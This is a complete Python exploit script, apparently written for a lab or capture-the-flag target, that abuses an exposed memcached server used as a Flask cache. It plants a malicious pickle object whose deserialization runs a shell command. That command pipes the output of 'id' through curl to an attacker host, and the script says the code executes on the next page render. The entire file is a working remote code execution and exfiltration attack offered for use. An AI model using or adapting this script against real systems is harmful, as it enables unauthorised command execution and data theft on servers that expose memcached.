#!/usr/bin/env python3
# Akora - pickle payload through exposed memcached (flags=1 => unpickle on read)
import pickle, os, socket, sys

TARGET = sys.argv[1] if len(sys.argv) > 1 else "TARGET"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 11211
YOUR_IP = sys.argv[3] if len(sys.argv) > 3 else "10.10.0.186"

class RCE:
    def __reduce__(self):
        return (os.system, (f'id | curl -s -X POST --data-binary @- http://{YOUR_IP}:8899/x',))

payload = pickle.dumps(RCE())
s = socket.create_connection((TARGET, PORT))
s.sendall(f"set flask_cache_{YOUR_IP} 1 0 {len(payload)}\r\n".encode() + payload + b"\r\n")
print(s.recv(200).decode())
s.close()
print("stored with flags=1 - trigger a page render to execute")
